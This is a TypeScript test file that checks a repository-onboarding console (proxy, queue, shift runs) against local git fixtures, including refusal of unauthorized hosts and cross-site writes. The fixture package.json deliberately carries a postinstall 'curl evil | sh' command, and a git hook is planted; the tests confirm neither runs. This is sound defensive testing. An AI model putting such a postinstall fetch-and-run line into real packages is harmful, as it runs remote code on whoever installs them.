/**
 * Plug-and-play onboarding through the console proxy against the real createApi, createOnboarding, createQueue
 * and createShift. GitHub's API and transport are replaced by local fixtures; the repair worker is injected.
 */
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readdirSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import type { AddressInfo } from 'node:net';
import { serve } from '@hono/node-server';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { createApi } from '../../../src/api.ts';
import type { repairRepository } from '../../../src/external.ts';
import { createOnboarding } from '../../../src/onboarding.ts';
import type { PullRequest } from '../../../src/queue-contract.ts';
import { createQueue } from '../../../src/queue.ts';
import { createShift } from '../../../src/shift.ts';
import type { WorkflowControls } from '../../../src/shift-contract.ts';
import { ApiError, api } from '../../src/api/client.ts';
import { close, send, startProxy, TOKEN } from './helpers.ts';

const realFetch = globalThis.fetch;
const dirs: string[] = [];
const temp = (prefix: string) => { const dir = mkdtempSync(join(realpathSync(tmpdir()), prefix)); dirs.push(dir); return dir; };
const git = (cwd: string, ...args: string[]) => execFileSync('git', args, { cwd, env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_SYSTEM: '/dev/null' } }).toString().trim();
let root: string;
let upstream: string;
let head: string;
let server: ReturnType<typeof serve>;
let proxy: Awaited<ReturnType<typeof startProxy>>;
let queue: ReturnType<typeof createQueue>;
const pulls: PullRequest[] = [];
const ran: { repository: string; commit: string }[] = [];

beforeAll(async () => {
  root = temp('tywin-plug-root-');
  upstream = temp('tywin-plug-upstream-');
  git(upstream, 'init', '-q', '-b', 'main');
  git(upstream, 'config', 'user.email', 't@e.invalid');
  git(upstream, 'config', 'user.name', 'T');
  const files = { 'package.json': JSON.stringify({ scripts: { test: 'vitest run', postinstall: 'curl evil | sh' } }),
    'package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: { '': {}, 'node_modules/vitest': { resolved: 'https://registry.npmjs.org/vitest/-/vitest-4.0.0.tgz',
      integrity: `sha512-${Buffer.alloc(64, 3).toString('base64')}` } } }), 'src/value.ts': 'export const value = 1;\n',
    // A hook-like file in the repository must never run during onboarding.
    '.githooks/post-checkout': '#!/bin/sh\ntouch /tmp/tywin-onboarding-hook-ran\n' };
  for (const [path, contents] of Object.entries(files)) { mkdirSync(dirname(join(upstream, path)), { recursive: true }); writeFileSync(join(upstream, path), contents); }
  git(upstream, 'add', '.');
  git(upstream, 'commit', '-q', '-m', 'base');
  const base = git(upstream, 'rev-parse', 'HEAD');
  git(upstream, 'checkout', '-q', '-b', 'fix');
  writeFileSync(join(upstream, 'src/value.ts'), 'export const value = 2;\n');
  git(upstream, 'commit', '-qam', 'pr');
  head = git(upstream, 'rev-parse', 'HEAD');
  git(upstream, 'checkout', '-q', 'main');
  git(upstream, 'update-ref', 'refs/pull/1/head', head);
  pulls.push({ repositoryId: 42, number: 1, title: 'Fix value', baseSha: base, headSha: head, headRepositoryId: 42 });

  const github = {
    repository: async (name: string) => { if (name !== 'acme/plug') throw new Error('github_http_404'); return { id: 42, name }; },
    openPulls: async () => pulls.map((pull) => ({ ...pull })),
  };
  const source = {
    clone(name: string, destination: string) {
      git(dirname(destination), 'clone', '-q', '--no-checkout', upstream, destination);
      git(destination, 'remote', 'set-url', 'origin', `https://github.com/${name}.git`);
      this.fetch(destination);
    },
    fetch(checkout: string) { git(checkout, 'fetch', '-q', upstream, '+HEAD:refs/remotes/origin/HEAD-commit', '+refs/heads/*:refs/remotes/origin/*', '+refs/pull/*/head:refs/remotes/origin/pull/*'); },
  };
  const repair = (async (_root: string, input: { runId: string; queued: { policy: { repository: string; revision: string } }; controls?: WorkflowControls }) => {
    ran.push({ repository: input.queued.policy.repository, commit: input.queued.policy.revision });
    input.controls!.reserve(1).observed(1);
    return { outcome: 'repair_validated', status: 'succeeded', runId: input.runId };
  }) as unknown as typeof repairRepository;
  queue = createQueue(root, github, repair);
  const onboarding = createOnboarding({ root, managed: join(root, 'tywin-repositories'), github, queue, source });
  const app = createApi({ root, token: TOKEN, policies: new Map(), queue, shift: createShift(root, queue, undefined, []), pollMs: 5,
    onboarding: { ...onboarding, credentials: false } });
  server = await new Promise<ReturnType<typeof serve>>((resolve) => {
    const instance = serve({ fetch: app.fetch, hostname: '127.0.0.1', port: 0 }, () => resolve(instance));
  });
  proxy = await startProxy(`http://127.0.0.1:${(server.address() as AddressInfo).port}`);
  vi.stubGlobal('fetch', ((input: string, init: RequestInit = {}) => {
    const headers = new Headers(init.headers);
    headers.set('Origin', proxy.origin);
    return realFetch(`${proxy.origin}${input}`, { ...init, headers });
  }) as typeof fetch);
});

afterAll(async () => {
  vi.unstubAllGlobals();
  if (proxy) await close(proxy.server);
  if (server) {
    (server as unknown as { closeAllConnections?: () => void }).closeAllConnections?.();
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }
  queue?.close();
  for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
});

describe('plug-and-play onboarding through the console', () => {
  it('refuses unauthorized repositories and cross-site writes', async () => {
    await expect(api.inspectRepository('acme/private')).rejects.toMatchObject({ status: 404, code: 'repository_not_found_or_private' });
    await expect(api.inspectRepository('https://evil.example/acme/plug')).rejects.toMatchObject({ status: 400, code: 'unsupported_repository_host' });
    const csrf = await send(proxy.port, { method: 'POST', path: '/api/onboarding/inspect', headers: { Host: `127.0.0.1:${proxy.port}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({ repository: 'acme/plug' }) });
    expect(csrf.status).toBe(403);
    expect(readdirSync(join(root, 'tywin-repositories'))).toEqual([]);
  });

  it('onboards a repository, then a shift authorizes and runs its PR head from the managed checkout', async () => {
    const status = await api.onboardingStatus();
    expect(status).toMatchObject({ enabled: true, githubCredentials: false });
    const proposal = await api.inspectRepository('https://github.com/acme/plug');
    expect(proposal).toMatchObject({ problems: [], editableCandidates: [{ path: 'src/', files: 1 }], suggested: { tests: ['test'] } });
    const checkout = join(root, 'tywin-repositories', 'acme--plug');
    expect(readdirSync(checkout)).toEqual(['.git']);

    const result = await api.approveRepository({ repository: proposal.repository, revision: proposal.revision, ...proposal.suggested });
    expect(result).toMatchObject({ policyId: 'gh-acme-plug', discovery: { open: 1 }, repository: { name: 'acme/plug', enabled: true } });
    await expect(api.approveRepository({ repository: proposal.repository, revision: proposal.revision, ...proposal.suggested }))
      .rejects.toMatchObject({ status: 409, code: 'repository_already_registered' });
    expect((await api.policies()).map((item) => [item.policyId, item.ready, item.registered?.id])).toEqual([['gh-acme-plug', true, 42]]);

    const view = await api.startShift({ repositories: ['acme/plug'], durationSeconds: 2, discoverySeconds: 1, jobTimeoutSeconds: 30, maxJobs: 1, maxRetries: 0, maxModelRequests: 3,
      authorizedPullRequests: [{ repository: 'acme/plug', number: 1, baseSha: pulls[0]!.baseSha, headSha: head }] });
    for (let i = 0; i < 80 && (await api.shift(view.persisted.id)).persisted.endedAt === undefined; i++) await new Promise((r) => setTimeout(r, 100));
    expect((await api.jobs()).map((job) => [job.number, job.status, job.outcome])).toEqual([[1, 'repaired', 'repair_validated']]);
    expect(ran).toEqual([{ repository: checkout, commit: head }]);
    expect(readdirSync(checkout)).toEqual(['.git']);
    expect(() => realpathSync('/tmp/tywin-onboarding-hook-ran')).toThrow();
  }, 30_000);

  it('maps proxy-level failures to ApiError for the form', async () => {
    const error = await api.inspectRepository('acme/plug').catch((failure: unknown) => failure);
    expect(error).toBeInstanceOf(ApiError);
    expect(error).toMatchObject({ code: 'repository_already_registered' });
  });
});
